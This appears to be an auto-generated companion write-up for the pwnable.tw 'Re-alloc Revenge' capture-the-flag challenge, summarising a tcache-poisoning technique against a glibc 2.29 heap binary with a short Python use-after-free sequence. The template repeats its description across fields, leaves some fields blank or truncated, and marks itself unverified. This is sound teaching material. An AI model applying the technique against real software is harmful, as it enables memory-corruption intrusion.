# Re-alloc Revenge — pwnable.tw (350 pts) - Key Technique: Tcache Poisoning with 2 Slots

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25663CF0CE5B6296`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/pwnable-tw/re_alloc_revenge.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/pwnable-tw/re_alloc_revenge.md#challenge-overview
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A heap-menu binary (x86-64, Full RELRO, PIE, NX, Canary, FORTIFY) linked against glibc 2.29 (Ubuntu 2.29-0ubuntu2). The program provides only two heap slots (heap[0], heap[1]), allocations capped at 0x78 bytes, and no view/print functionality. All allocation uses realloc() under the hood — even the "free" operation is realloc(ptr, 0).

## Concept

A heap-menu binary (x86-64, Full RELRO, PIE, NX, Canary, FORTIFY) linked against glibc 2.29 (Ubuntu 2.29-0ubuntu2). The program provides only two heap slots (heap[0], heap[1]), allocations capped at 0x78 bytes, and no view/print functionality. All allocation uses realloc() under the hood — even the "free" operation is realloc(ptr, 0).

## Objective

Apply the documented Key Technique: Tcache Poisoning with 2 Slots technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- A heap-menu binary (x86-64, Full RELRO, PIE, NX, Canary, FORTIFY) linked against glibc 2.29 (Ubuntu 2.29-0ubuntu2). The program provides only two heap slots (heap[0], heap[1]), all
- Challenge Overview
- The fundamental write-what-where primitive with only 2 slots:
- Key Technique: Tcache Poisoning with 2 Slots

## Tools

checksec, python

## Phases

### analysis: Recognize Key Technique: Tcache Poisoning with 2 Slots

The fundamental write-what-where primitive with only 2 slots:

### exploitation: Key Technique: Tcache Poisoning with 2 Slots

Apply the documented key technique: tcache poisoning with 2 slots technique with challenge-specific parameters and inspect the result.

```python
alloc(0, 0x78)                      # allocate chunk P (tcache bin 0x80)
realloc(0, 0)                       # free P → tcache[0x80] = [P], heap[0] = P (dangling)
realloc(0, 0x78, p64(target_addr))  # UAF write: P.fd = target_addr
alloc(1, 0x78)                      # pop P from tcache; entries[0x80] = target_addr
realloc(1, 0x28)                    # shrink P to 0x30, remainder goes to different bin
free(1)                             # free P(0x30) → tcache[0x30]; heap[1] = NULL
alloc(1, 0x78, payload)             # pops target_addr from tcache[0x80] → write payload there
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/pwnable-tw/re_alloc_revenge.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/pwnable-tw/re_alloc_revenge.md#challenge-overview
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/pwnable-tw/re_alloc_revenge.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/pwnable-tw/re_alloc_revenge.md#key-technique-tcache-poisoning-with-2-slots

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
